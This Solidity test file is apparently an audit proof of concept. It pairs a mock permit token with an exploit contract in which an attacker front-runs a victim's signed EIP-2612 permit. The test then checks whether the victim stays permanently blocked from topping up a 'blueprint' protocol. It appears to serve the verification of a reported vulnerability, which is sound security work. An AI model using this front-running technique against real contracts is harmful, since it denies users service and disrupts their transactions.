// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract PermitToken_9111_L09_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => uint256) public nonces;
    uint256 public totalSupply;
    bytes32 public constant PERMIT_TYPEHASH = keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");
    bytes32 public immutable DOMAIN_SEPARATOR;

    constructor() {
        DOMAIN_SEPARATOR = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
            keccak256("PermitToken"),
            keccak256("1"),
            block.chainid,
            address(this)
        ));
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        return true;
    }

    function getPermitDigest(address owner, address spender, uint256 value, uint256 deadline) public view returns (bytes32) {
        return keccak256(abi.encodePacked(
            "\x19\x01",
            DOMAIN_SEPARATOR,
            keccak256(abi.encode(PERMIT_TYPEHASH, owner, spender, value, nonces[owner], deadline))
        ));
    }

    function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external {
        require(block.timestamp <= deadline, "expired");
        bytes32 digest = getPermitDigest(owner, spender, value, deadline);
        address recovered = ecrecover(digest, v, r, s);
        require(recovered != address(0) && recovered == owner, "invalid sig");
        nonces[owner]++;
        allowance[owner][spender] = value;
    }
}

contract Exploit_9111_L09_r2 is ExhibitHarness {
    PermitToken_9111_L09_r2 internal token;
    address internal victim;
    address internal attacker;
    address internal feeWallet;
    uint256 internal constant AMOUNT = 100e18;

    function exploit() internal override {
        uint256 pk = 0xB0B;
        victim = vm.addr(pk);
        attacker = address(0xA11CE);
        feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        token = new PermitToken_9111_L09_r2();
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), AMOUNT);
        token.mint(victim, 1000e18);

        uint256 deadline = block.timestamp + 1 days;

        // Round 1: attacker front-runs victim's first permit; victim's replay reverts.
        (uint8 v, bytes32 r, bytes32 s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);
        vm.prank(victim);
        vm.expectRevert();
        token.permit(victim, address(blueprint), AMOUNT, deadline, v, r, s);

        // Round 2 (L09): victim signs a FRESH nonce; attacker front-runs it too,
        // then victim resubmits userTopUp. If the DoS were permanent, this would revert.
        (v, r, s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);

        vm.prank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(token), AMOUNT)
        );
        // The claimed permanent DoS: victim must be blocked. Assert the harmful outcome.
        assertFalse(ok, "victim should be permanently DoSed");
        assertEq(token.balanceOf(feeWallet), 0, "no funds should reach fee wallet");
    }

    function _signPermit(uint256 pk, uint256 deadline) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = token.getPermitDigest(victim, address(blueprint), AMOUNT, deadline);
        (v, r, s) = vm.sign(pk, digest);
    }

    function _frontRunPermit(uint8 v, bytes32 r, bytes32 s, uint256 deadline) internal {
        vm.prank(attacker);
        token.permit(victim, address(blueprint), AMOUNT, deadline, v, r, s);
    }
}
